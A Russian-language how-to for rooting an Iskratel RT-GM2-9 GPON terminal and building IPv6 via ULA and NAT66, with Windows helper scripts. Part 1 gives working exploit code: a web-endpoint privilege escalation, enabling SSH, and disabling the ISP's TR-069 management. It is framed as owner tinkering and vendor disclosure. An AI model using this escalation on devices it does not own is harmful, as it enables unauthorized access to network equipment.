# Root на Ростелеком-терминале и рабочий IPv6 через NAT66

> Практическая инструкция: как получить root на оптическом терминале Iskratel RT-GM2-9, включить IPv6 в условиях, когда провайдер не выдаёт префикс-делегацию, и довести дело до рабочего IPv6 на Windows-ПК — с батником, который поднимает всё одной кнопкой.

Всё описанное проверено на живом устройстве. Каждый шаг заканчивается проверкой, а не «должно работать».

## Структура репозитория

```
.
├── README.md                  ← эта статья
├── LICENSE
└── scripts/
    ├── IPv6_FIX.bat           ← запуск с самоподъёмом прав администратора
    ├── IPv6_FIX.ps1           ← основная логика для Windows
    └── radvd_br2.conf         ← готовый конфиг radvd для роутера
```

Скрипты для Windows лежат рядом в одной папке и запускаются двойным кликом по `IPv6_FIX.bat`.

---

## Оглавление

- [Что за устройство](#что-за-устройство)
- [Часть 0. Подготовка](#часть-0-подготовка)
- [Часть 1. Root на терминале](#часть-1-root-на-терминале)
- [Часть 2. Разведка IPv6](#часть-2-разведка-ipv6)
- [Часть 3. LAN: ULA + NAT66](#часть-3-lan-ula--nat66)
- [Часть 4. Почему маршруты не доходят](#часть-4-почему-маршруты-не-доходят-главная-загадка)
- [Часть 5. Сторона Windows](#часть-5-сторона-windows)
- [Часть 6. Батник](#часть-6-батник)
- [Часть 7. Что не переживает перезагрузку](#часть-7-что-не-переживает-перезагрузку)
- [Шпаргалка по граблям](#шпаргалка-по-граблям)
- [Итог](#итог)

---

## Что за устройство

| Параметр | Значение |
|---|---|
| Модель | Iskratel RT-GM2-9 (Innbox) |
| Тип | GPON оптический терминал |
| Прошивка | 1.6.1381 (22.04.2025) |
| Веб-интерфейс | `http://192.168.0.1`, `Server: Innbox_webserv` |
| Ядро | Linux 3.18.21, MIPS |
| Провайдер | Ростелеком (`customer_id="ROS"`) |
| Прошивка-сборка | `buildmodel=RTGM3`, `configver=4` |

Терминал работает на урезанном busybox. Из коробки доступен только веб-интерфейс с группой прав `2` (обычный пользователь), а половина настроек заблокирована заглушками вида:

```javascript
if (customer == "ROS") { alert("abnormal operation!"); return false; }
```

Именно это и предстоит обойти.

---

## Часть 0. Подготовка

Нужно:

- Python 3 с `requests` (для работы с веб-эндпоинтами)
- SSH-клиент OpenSSH
- Терпение: dropbear на устройстве древний

Все запросы к `192.168.0.1` идут **мимо прокси**. Если у вас поднят системный VPN или HTTP-прокси, локальный адрес в него не должен попадать:

```python
session = requests.Session()
session.trust_env = False   # игнорировать HTTP_PROXY / HTTPS_PROXY
```

Для curl — `--noproxy '*'`.

> **Важно про куки.** Веб-морда этого терминала хранит сессию не в cookie, а внутри TCP-соединения. Поэтому все запросы надо делать в рамках **одного** `requests.Session()` — не пересоздавая объект между шагами.

---

## Часть 1. Root на терминале

Схема целиком:

```mermaid
flowchart LR
    A["Веб-морда<br/>192.168.0.1"] -->|"POST /login.htm"| B["Сессия<br/>group = 2"]
    B -->|"GET conSession.htm"| C["sessionKey"]
    C -->|"mt_admin_tl.xgi<br/>set/sys/user:2/group=0"| D["group = 0<br/>currentUserGroup = 4"]
    D -->|"mt_acremote_tl.xgi"| E["dropbear<br/>порт 22"]
    E -->|"admin + пароль веба"| F["uid=0 gid=0"]
```

### Шаг 1.1. Логин и получение sessionKey

Логин — обычный POST, но пароль передаётся уже хешированным:

```python
import hashlib, requests

session = requests.Session()
session.trust_env = False

password = "ваш_пароль_веб_админа"
md5 = hashlib.md5(password.encode()).hexdigest()

r = session.post("http://192.168.0.1/login.htm", data={
    "f_username": "admin",
    "f_password": md5,
    "f_currURL": "",
    "pwd": "",
}, allow_redirects=False)
```

Дальше нужен `sessionKey` — это внутренний токен для всех `.xgi`-эндпоинтов. Берётся он отдельным запросом и отдаётся **чистым текстом**:

```python
import random
key = session.get(
    "http://192.168.0.1/advanced/conSession.htm",
    params={"id": random.randint(100000, 999999)}
).text.strip()
```

### Шаг 1.2. Повышение группы

Ключевой эндпоинт — управление пользователями. В нём можно записать произвольное поле любому пользователю, в том числе себе:

```python
r = session.get(
    "http://192.168.0.1/maintenance/mt_admin_tl.xgi",
    params={
        "sessionKey": key,
        "set/sys/user:2/group": "0",          # ← вот это
        "EXE": "logger_gui,superadmin,admin",
        "CMT": "0",
    },
    allow_redirects=False,
)
```

Как понять, что получилось:

| Ответ | Значение |
|---|---|
| `302 → mt_admin_tl.htm?sessionKey=…` | ✅ успех |
| `302 → mt_show_msg_tl.htm?type=-1` | ❌ отказ |

Проверять права надо **на живой странице**, а не на `/login.htm`:

```python
html = session.get("http://192.168.0.1/maintenance/mt_admin_tl.htm").text
# ищем currentUserGroup
```

На `/login.htm` всегда будет `2` — это кэш, не пугайтесь.

Целевое значение — **`currentUserGroup=4`**. Это и есть root-контекст в веб-морде.

### Шаг 1.3. Включение SSH

Теперь, имея группу 4, можно открыть удалённый доступ — через тот же приём с `setPath`:

```python
r = session.get(
    "http://192.168.0.1/maintenance/mt_acremote_tl.xgi",
    params={
        "sessionKey": key,
        "setPath": "/InternetGatewayDevice/UserInterface/RemoteAccess:1/",
        "IP": "0.0.0.0",
        "Mask": "0.0.0.0",
        "Protocol": "SSH",
        "Enable": "1",
        "Port": "22",
        "Interface": ("InternetGatewayDevice.LANDevice.1."
                      "LANHostConfigManagement.IPInterface.1."),
        "endSetPath": "1",
        "CMT": "0",
        "APPLY": "1",
    },
)
```

> Под группой 2 этот же запрос отдаёт `type=-1`. То есть эндпоинт существует, но прав не хватает — сначала группа, потом SSH.

### Шаг 1.4. Вход по SSH

Устройство поднимает **dropbear 2012.55**. Современный OpenSSH по умолчанию с ним не договорится — нужны старые алгоритмы явно:

```bash
ssh -o StrictHostKeyChecking=no \
    -o UserKnownHostsFile=/dev/null \
    -o LogLevel=ERROR \
    -o HostKeyAlgorithms=ssh-rsa \
    -o PubkeyAcceptedAlgorithms=ssh-rsa \
    -o KexAlgorithms=diffie-hellman-group1-sha1 \
    -o Ciphers=aes128-ctr \
    -o MACs=hmac-sha1 \
    -o PreferredAuthentications=password \
    -o NumberOfPasswordPrompts=1 \
    -p 22 admin@192.168.0.1 'id'
```

Логин `admin`, пароль — **тот же, что от веб-интерфейса**. Результат:

```
uid=0 gid=0
```

Root получен.

> Paramiko тут не подойдёт: в новых версиях выпилены `group1-sha1` и `aes128-cbc`, падает с `ValueError: unknown cipher`. Только CLI-клиент.

### Шаг 1.5. Отключить TR-069 (обязательно)

Это не паранойя. У Ростелекома работает ACS по адресу `http://10.143.57.20:7547/`, и он **может откатить ваши настройки или залить прошивку**. Отключаем до того, как начнём что-то менять.

Через веб это сделать нельзя — в `sp_tr069_tl.htm` стоит та самая заглушка `if(customer=="ROS")`. Правильный путь — утилита `csmconf`, которая пишет напрямую в базу конфигурации:

```sh
csmconf -s /InternetGatewayDevice/ManagementServer/EnableCWMP 0
csmctl apply CWMP
kill -9 $(pgrep easycwmpd)
csmctl savecfg
```

`csmctl savecfg` — критично: без него правки живут только в памяти и умрут при перезагрузке.

### Куда садится конфиг

| Путь | Тип ФС | Переживает ребут |
|---|---|---|
| `/etc` | tmpfs поверх squashfs | ❌ нет |
| `/var` | ramfs | ❌ нет |
| `/var/SaaS` | jffs2 (mtd14) | ✅ да |
| mtd8 «config» | флеш, `INNDACFG1` + gzip | ✅ да |

Отсюда правило: **всё, что должно выжить, кладём в `/var/SaaS/` или пишем через `csmconf` + `savecfg`**.

---

## Часть 2. Разведка IPv6

Прежде чем что-то настраивать — выяснить, что реально даёт провайдер. Три проверки.

### 2.1. Даёт ли он IPv6 вообще?

Включаем глобально и смотрим на WAN-интерфейс:

```sh
csmconf -s /InternetGatewayDevice/X_INNBOX_IPv6Enabled 1
csmctl apply IPv6

ifconfig ppp0.1 | grep "Scope:Global"
```

Если строка появилась — IPv6 есть:

```
inet6 addr: 2a00:b440:7b:9d3e:200:ff:fe00:0/64 Scope:Global
```

### 2.2. Ходит ли трафик наружу?

С самого роутера:

```sh
ping6 -I ppp0.1 2a00:1450:4010:c0e::64
```

`0% packet loss` — канал живой.

### 2.3. Даёт ли провайдер префикс-делегацию (PD)?

Вот главный вопрос. Запускаем dhcp6c в отладочном режиме:

```sh
dhcp6c -dD -c /var/dhcp6c.conf ppp0.1
```

Ответ в логе:

```
no prefixes
no addresses
```

**Это и определяет всю дальнейшую схему.** PD нет — значит раздать настоящие публичные адреса на LAN невозможно. Никакой SLAAC с провайдерским префиксом не получится.

### 2.4. Побочная находка: префикс динамический

За время сессии WAN-префикс сменился трижды:

```
2a00:b440:85:cb08::/64
2a00:b440:7b:9d3e:56c2:50ff:fedd:a0e9/64
2a00:b440:7b:9d3e:200:ff:fe00:0/64
```

Даже если бы PD был, строить LAN на этом префиксе — значит ловить обрыв при каждом переподключении.

**Вывод:** единственная стабильная схема — собственный ULA-префикс на LAN плюс NAT66 на роутере.

---

## Часть 3. LAN: ULA + NAT66

### Схема

```
   ПК  fd2a:b440:85:cb08:xxxx:.../64
        │
        │  RA (radvd на br2)
        ▼
   [br2]  fd2a:b440:85:cb08::1/64  +  fe80::1
        │
        │  NAT66 MASQUERADE
        ▼
   [ppp0.1]  2a00:b440:...:.../64   ← DHCPv6 от провайдера (динамический)
        │
        ▼
    интернет
```

Ключевая идея: внутри сети ходим по стабильному ULA, а на выходе подменяем адрес на текущий WAN-GUA. Ту же роль, что NAT для IPv4, только для IPv6.

### 3.1. Адрес на LAN-интерфейс

```sh
ip -6 addr add fd2a:b440:85:cb08::1/64 dev br2
```

Выбор `fd2a::/…` не случаен: это диапазон ULA (`fc00::/7`), зарезервированный под локальные сети. Он не пересечётся ни с чем в интернете.

> Через веб-морду это делается страницей `sp_ipv6_lan_tl.xgi` в режиме `StaticDelegated=1`. Но учтите: **прямая запись в `RadVDConfigManagement/...` через `csmconf` не читается обратно** — настройка применится частично. Только через xgi или руками.

### 3.2. Включить форвардинг и NAT66

```sh
echo 1 > /proc/sys/net/ipv6/conf/all/forwarding

ip6tables -t nat -A POSTROUTING -o ppp0.1 -j MASQUERADE
ip6tables -I FORWARD 1 -i br2    -o ppp0.1 -j ACCEPT
ip6tables -I FORWARD 2 -i ppp0.1 -o br2    -j ACCEPT
```

По умолчанию `FORWARD` в DROP — поэтому нужны оба правила, в обе стороны.

Ещё стоит отключить DAD на LAN, иначе адрес «висит» в состоянии `tentative` несколько секунд:

```sh
echo 0 > /proc/sys/net/ipv6/conf/br2/accept_dad
```

### 3.3. radvd: конфиг, который работает

Файл — в `/var/SaaS/ra_final.conf` (jffs2, переживёт ребут):

```
interface br2
{
	AdvSendAdvert on;
	MaxRtrAdvInterval 40;
	MinRtrAdvInterval 30;
	AdvCurHopLimit 64;
	AdvManagedFlag off;
	AdvDefaultPreference medium;
	AdvOtherConfigFlag on;
	AdvDefaultLifetime 1800;
	AdvReachableTime 30000;
	AdvRetransTimer 1000;
	AdvLinkMTU 1500;

	prefix fd2a:b440:85:cb08::/64
	{
		AdvOnLink on;
		DecrementLifetimes on;
		AdvAutonomous on;
		AdvValidLifetime 2592000;
		AdvPreferredLifetime 604800;
	};

	route fd2a:b440:85:cb08::/64
	{
		AdvRoutePreference high;
		AdvRouteLifetime 1800;
	};

	RDNSS fd2a:b440:85:cb08::1
	{
		AdvRDNSSPreference 8;
		AdvRDNSSOpen off;
	};
};
```

Запуск:

```sh
radvd -C /var/SaaS/ra_final.conf -p /var/run/radvd_br2.pid
```

> **Ловушка №1:** `AdvRouteLifetime infinity` — **не ставить**. Windows такой маршрут молча игнорирует. Только конкретное число.
>
> **Ловушка №2:** свой pid-файл (`-p`) обязателен. Если два radvd делят один pid-файл, второй перезаписывает первый, и `killall radvd` начинает вести себя непредсказуемо.

### 3.4. Проверка RA

```sh
radvdump
```

Ожидаемый вывод — **один** чистый RA:

```
AdvDefaultLifetime 1800
prefix fd2a:b440:85:cb08::/64
    AdvOnLink on
    AdvAutonomous on
```

Если видите RA с `AdvDefaultLifetime 0` или `AdvValidLifetime 0` — это **прощальные** пакеты, и они стирают маршруты на клиентах. Читайте следующую часть.

---

## Часть 4. Почему маршруты не доходят (главная загадка)

Симптом был такой: RA приходят идеальные, Windows создаёт адреса по SLAAC — **но маршрутов не появляется**. Ни `::/0`, ни on-link на префикс.

Перебрал по очереди:

| Гипотеза | Проверка | Итог |
|---|---|---|
| Конфиг radvd битый | подсунул 6 разных вариантов | ❌ не причина |
| `AdvOnLink` выключен | включил явно, `high` preference | ❌ не причина |
| Флаг M/O неправильный | M=off, O=on | ❌ не причина |
| RADVD отключён в базе | `RADVD/Enabled=0` + apply | ❌ поднимается всё равно |
| Segmentation fault radvd на `infinity` | держал конфиг 40 с | ❌ живёт нормально |
| Windows глючит | три разных префикса: ULA, `2001:db8`, тестовый GUA | ❌ одинаково |

А потом выяснилось: **radvd перезапускался каждые 3–10 секунд.** PID менялся на глазах: `693 → 1016 → 1240 → 1454 → смерть`.

И каждый рестарт слал прощальный RA с нулевыми lifetime. Windows их честно применял и стирал только что полученный маршрут. Классическая гонка: получить маршрут и тут же потерять.

### Кто дёргал radvd

```mermaid
flowchart TD
    P["Провайдер<br/>RA каждые 10 с"] --> R["rdisc6 -r 10000 ppp0.1"]
    R --> S["/var/rdisc6.sh"]
    S --> F["csmctl fad rdisc6script"]
    F --> G["fad перегенерирует<br/>/var/radvd_br2.conf"]
    G --> H["radvd restart"]
    H --> I["прощальный RA<br/>lifetime = 0"]
    I --> J["Windows стирает маршрут"]
    J --> K["RA приходят,<br/>маршрутов нет"]
```

Разбор по шагам:

1. Провайдер шлёт RA на `ppp0.1` раз в 10 секунд.
2. `rdisc6` их слушает и при каждом новом пишет данные в `/var/run/rainfo`.
3. Скрипт `/var/rdisc6.sh` дёргает `csmctl fad rdisc6script br2 ppp0.1 …`
4. Демон `fad` перегенерирует `/var/radvd_br2.conf` **из шаблона, вшитого в собственный бинарник**.
5. radvd перезапускается, чтобы подхватить новый конфиг.
6. При остановке radvd отправляет прощальный RA.

Отсюда, кстати, и «качель» размера файла конфига 601 ↔ 605 байт — индикатор, кто именно его перезаписал: шаблон из `fad` или мой файл.

Почему правки `/var/radvd_br2.conf` не помогали: **шаблон зашит внутрь `/usr/sbin/fad`** (offsets `AdvDefaultLifetime` 0x10d7d5/0x1122d1, `AdvRouteLifetime` 0x112472/0x112492). Любая правка файла затирается при следующем срабатывании.

### Лечение

```sh
killall rdisc6
killall radvd
radvd -C /var/SaaS/ra_final.conf -p /var/run/radvd_br2.pid
```

После этого radvd прожил **90 секунд одним PID** — вместо смены каждые 3 секунды. В `radvdump` за 30 секунд наблюдения: ровно один RA, `AdvDefaultLifetime 1800`, никаких нулевых.

### ⚠️ Чего делать нельзя

```sh
kill -9 $(pgrep -f "/usr/sbin/fad daemon")   # ← НЕ ДЕЛАТЬ
```

`fad` — не просто демон конфигурации. Он **кормит аппаратный watchdog**:

```
/userfs/bin/tcwdog -t 1 /dev/watchdog
```

Убьёте `fad` — через секунду роутер уйдёт в перезагрузку. Я проверил это на себе, чтобы не гадать. Чините не `fad`, а его триггер — `rdisc6`.

> Ещё один тупик: `mount --bind` для подмены бинарника. Ядро этого терминала не поддерживает — проверить не получится, подменить `fad` нельзя.

---

## Часть 5. Сторона Windows

Роутер готов, RA идут чистые. Казалось бы — всё. Но на Windows вылезли ещё две проблемы.

### Проблема 1. Windows не ставит маршруты из RA

Воспроизведено на трёх разных префиксах. Адрес по SLAAC создаётся, а маршрута нет:

```
netsh interface ipv6 show route
→ только /128 адреса и fe80::/64
→ ни ::/0, ни fd2a:...::/64
```

Лечится ручными маршрутами. **Запускать от администратора:**

```
netsh interface ipv6 add route fd2a:b440:85:cb08::/64 "Ethernet" ::
netsh interface ipv6 add route ::/0 "Ethernet" fe80::1
```

Проверка:

```powershell
Get-NetRoute -AddressFamily IPv6 |
  Where-Object { $_.DestinationPrefix -in '::/0','fd2a:b440:85:cb08::/64' } |
  Select DestinationPrefix, NextHop, Store
```

Хорошая новость: маршруты, добавленные так, ложатся в **persistent store** — переживают перезагрузку ПК без повторного запуска.

### Проблема 2. Windows выбирает неверный адрес-источник

Коварная. Канал работает, ping роутера проходит, а интернета нет: 100% потерь. При этом:

```powershell
ping -6 -S fd2a:b440:85:cb08:6600:6b89:1479:b96b 2606:4700:4700::1111
→ 0% потерь, 42 мс
```

То есть стоит указать адрес явно — всё летает. Значит NAT66 работает, а ломается **выбор source**.

Причина: на интерфейсе висели посторонние адреса (наследство моих тестовых RA), и Windows брал их как источник. Правила выбора (RFC 6724) отдают приоритет глобальному префиксу `::/0` (precedence 40) перед ULA `fc00::/7` (precedence 3).

Смотреть, какой адрес реально выбирается:

```powershell
(Find-NetRoute -RemoteIPAddress '2606:4700:4700::1111').SourceIPAddress
```

Должно вернуть `fd2a:...`.

### Что НЕ помогло

Поднять приоритет своего префикса:

```
netsh interface ipv6 add prefixpolicy prefix="fd2a:b440:85:cb08::/64" precedence=60 label=1
```

Строка появилась в таблице (`60 1 fd2a:...` — выше `::/0` с 40), но источник не изменился. RFC 6724 оказался сильнее.

### Что помогло

```powershell
Set-NetIPAddress -IPAddress <чужой_адрес> -SkipAsSource $true
```

Это не приоритет, который можно перебить, а прямой запрет: адрес нельзя использовать как источник.

### Ловушка

```
netsh interface ipv6 delete address "Ethernet" "2001:db8:aa:0:..."
```

Не работает с адресами, полученными по RA — ответ «не удалось удалить файл», адрес остаётся. Только `SkipAsSource` либо перезагрузка.

---

## Часть 6. Батник

Всё вышеописанное на стороне Windows собрано в два файла.

### `IPv6_FIX.bat` — обёртка с самоподъёмом прав

```batch
@echo off
title IPv6 FIX
net session >nul 2>&1
if %errorlevel% neq 0 (
    echo Требуются права администратора - перезапуск...
    powershell -NoProfile -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)
powershell -NoProfile -ExecutionPolicy Bypass -File "%~dp0IPv6_FIX.ps1"
```

Приём `net session` — стандартный способ проверить, есть ли права администратора, не вызывая ошибок. Если нет — перезапуск себя же через `RunAs`, откроется UAC.

`%~dp0` — путь к папке самого батника, поэтому файлы можно положить куда угодно.

### `IPv6_FIX.ps1` — основная логика

Сокращённо, суть:

```powershell
$ErrorActionPreference = 'Continue'
$ULA  = 'fd2a:b440:85:cb08::/64'
$GW   = 'fe80::1'
$RT   = 'fd2a:b440:85:cb08::1'
$TEST = '2606:4700:4700::1111'
$JUNK = @('2001:db8:aa:')      # мусорные префиксы от тестов

# ── 1. Найти интерфейс по ULA-адресу
$iface = Get-NetIPAddress -AddressFamily IPv6 -EA SilentlyContinue |
         Where-Object { $_.IPAddress -like 'fd2a:b440:85:cb08*' } |
         Select-Object -First 1

# fallback: через соседа fe80::1
if (-not $iface) {
    $nb = Get-NetNeighbor -AddressFamily IPv6 -IPAddress 'fe80::1' -EA SilentlyContinue |
          Where-Object { $_.State -ne 'Unreachable' } | Select-Object -First 1
    if ($nb) {
        $iface = Get-NetIPAddress -AddressFamily IPv6 -InterfaceIndex $nb.ifIndex -EA SilentlyContinue |
                 Select-Object -First 1
    }
}

# ── 2. Убрать мусорные адреса: удалить, не вышло — запретить как источник
foreach ($j in $JUNK) {
    $bad = Get-NetIPAddress -AddressFamily IPv6 -EA SilentlyContinue |
           Where-Object { $_.InterfaceIndex -eq $idx -and $_.IPAddress.StartsWith($j) }
    foreach ($b in $bad) {
        $null = netsh interface ipv6 delete address "$alias" "$($b.IPAddress)" 2>&1
        if (-not (Get-NetIPAddress -IPAddress $b.IPAddress -EA SilentlyContinue)) {
            continue                                    # удалился
        }
        Set-NetIPAddress -IPAddress $b.IPAddress -SkipAsSource $true -EA SilentlyContinue
    }
}

# ── 3. Маршруты
$null = netsh interface ipv6 delete route $ULA "$alias" 2>&1
$null = netsh interface ipv6 delete route ::/0  "$alias" 2>&1
netsh interface ipv6 add route $ULA "$alias" ::
netsh interface ipv6 add route ::/0  "$alias" $GW

# ── 4. Приоритет префикса
netsh interface ipv6 add prefixpolicy prefix="$ULA" precedence=60 label=1

# ── 5. Проверка
$src = (Find-NetRoute -RemoteIPAddress $TEST -EA SilentlyContinue |
        Select-Object -First 1).SourceIPAddress
$routerOk = (ping -6 -n 2 $RT   2>$null | Out-String) -match '\(0%'
$netOk    = (ping -6 -n 3 $TEST 2>$null | Out-String) -match '\(0%'
```

Что в итоге печатает:

```
=== IPv6 FIX ===
[1] Интерфейс: Ethernet (index 6)
[2] Чищу мусорные адреса...
    обработано: 0
[3] Маршруты...
    on-link fd2a:b440:85:cb08::/64  -> OK
    default via fe80::1 -> OK
[3b] Приоритет префикса fd2a... OK

=== ПРОВЕРКА ===
  source для интернета: fd2a:b440:85:cb08:6600:6b89:1479:b96b
  роутер  fd2a:b440:85:cb08::1 ... OK
  интернет 2606:4700:4700::1111 ... OK

IPv6 РАБОТАЕТ.
```

Логика диагностики в конце не «упало/не упало», а три разных диагноза:

| Ситуация | Сообщение |
|---|---|
| `$netOk` | IPv6 РАБОТАЕТ |
| Роутер OK, но source не `fd2a` | Мусорный адрес ещё держится → нужна перезагрузка |
| Роутер OK, source OK, интернета нет | Роутер виден, интернет нет → проблема на роутере |
| Роутер не OK | Роутер не виден по IPv6 → кабель/RA |

### Как проверить по-настоящему

Пинг — это ещё не интернет. Финальная проверка:

```powershell
(Invoke-WebRequest 'https://ipv6.icanhazip.com' -UseBasicParsing).Content
```

Возвращает вида `2a01:ecc0:1009:a000::2`. Значит прошёл реальный HTTPS-запрос по IPv6: ПК → роутер → NAT66 → провайдер → интернет. Вот это уже доказательство, а не «должно работать».

---

## Часть 7. Что не переживает перезагрузку

Честный раздел. Не всё автоматизировано.

| После ребута | Состояние |
|---|---|
| **ПК** | ✅ ничего делать не надо — маршруты в реестре, RA приходят |
| Конфиг `/var/SaaS/ra_final.conf` | ✅ остаётся (jffs2) |
| WAN-GUA на `ppp0.1` | ✅ поднимается сам по DHCPv6 |
| **radvd** | ❌ не запускается |
| **NAT66** | ❌ слетает |
| **`rdisc6`** | ❌ возвращается и снова ломает всё |

Причина: `/etc` — tmpfs, а `inittab` пуст, `/etc/init.d` содержит только `rcS`. Точки монтирования для пользовательского автозапуска в прошивке нет. Лезть в саму прошивку я не стал — риск получить кирпич выше выгоды.

### Процедура восстановления после ребута роутера

По SSH на терминал:

```sh
killall rdisc6 2>/dev/null
killall radvd  2>/dev/null

radvd -C /var/SaaS/ra_final.conf -p /var/run/radvd_br2.pid

ip6tables -t nat -A POSTROUTING -o ppp0.1 -j MASQUERADE
ip6tables -I FORWARD 1 -i br2    -o ppp0.1 -j ACCEPT
ip6tables -I FORWARD 2 -i ppp0.1 -o br2    -j ACCEPT
echo 1 > /proc/sys/net/ipv6/conf/all/forwarding
```

Потом на ПК — `IPv6_FIX.bat`.

---

## Шпаргалка по граблям

### Роутер (busybox)

Чего **нет** в прошивке, не тратьте время:

`base64`, `tcpdump`, `tail`, `md5sum`, `cksum`, `diff`, `sed -n …p`, `which`, `ip6tables -t raw` (модуля нет в ядре).

| Грабля | Решение |
|---|---|
| `cat > file <<EOF` через SSH | ломается (`here file: cannot open`). Заливать: `ssh 'cat > /path' < localfile` |
| Кириллица в удалённых командах | mojibake в выводе — только латиница |
| `kill -9 fad` | **ребут роутера** (watchdog). Чинить `rdisc6` |
| Правка `/var/radvd_br2.conf` | затирается — шаблон внутри бинарника `fad` |
| `mount --bind` | не поддерживается ядром |
| `radvd: already running` | свой pid-файл через `-p` |
| `RADVD/Enabled=0` | не помогает, radvd поднимается всё равно |

### Windows

| Грабля | Решение |
|---|---|
| Маршруты из RA не создаются | добавить вручную через `netsh add route` |
| `delete address` не удаляет RA-адреса | `Set-NetIPAddress -SkipAsSource $true` |
| `prefixpolicy precedence=60` не влияет | то же — `SkipAsSource` |
| Кириллица в PowerShell | mojibake — ориентироваться на `0%`, `True/False`, `$LASTEXITCODE` |
| `Get-NetFirewallRule` → PermissionDenied | нужна элевированная сессия |

### Диагностика

```powershell
# какой адрес реально пойдёт как источник
(Find-NetRoute -RemoteIPAddress '2606:4700:4700::1111').SourceIPAddress

# что реально в RA
radvdump                        # на роутере

# жив ли канал в принципе, мимо выбора source
ping -6 -S fd2a:b440:85:cb08:6600:6b89:1479:b96b 2606:4700:4700::1111
```

---

## Итог

Что получилось:

- **Root** на терминале через повышение группы в `mt_admin_tl.xgi`, плюс SSH и отключённый TR-069
- **IPv6 работает**, проверено HTTPS-запросом, а не пингом
- **Схема ULA + NAT66** — единственная стабильная при отсутствии PD и динамическом WAN-префиксе
- **Найдена и устранена** причина «RA есть, маршрутов нет» — цикл `rdisc6 → fad → restart radvd → прощальный RA`
- **Батник**, который поднимает IPv6 на ПК одной кнопкой и сам ставит диагноз

Что осталось ручным: автозапуск на роутере после перезагрузки. Шесть команд из раздела выше, минута работы.

---

## Предупреждение

Всё это делалось на **своём** оборудовании, в своей сети, для собственных нужд. Терминал принадлежит провайдеру по договору аренды — вмешательство в его прошивку и настройки может нарушать условия договора, а неумелые действия способны оставить вас без связи.

Описание уязвимости (повышение прав через `mt_admin_tl.xgi`) публикуется как иллюстрация слабого места в прошивке — это повод для вендора закрыть дыру, а не приглашение ломать чужие устройства. Не применяйте на оборудовании, которое вам не принадлежит.

Все действия — на ваш риск.
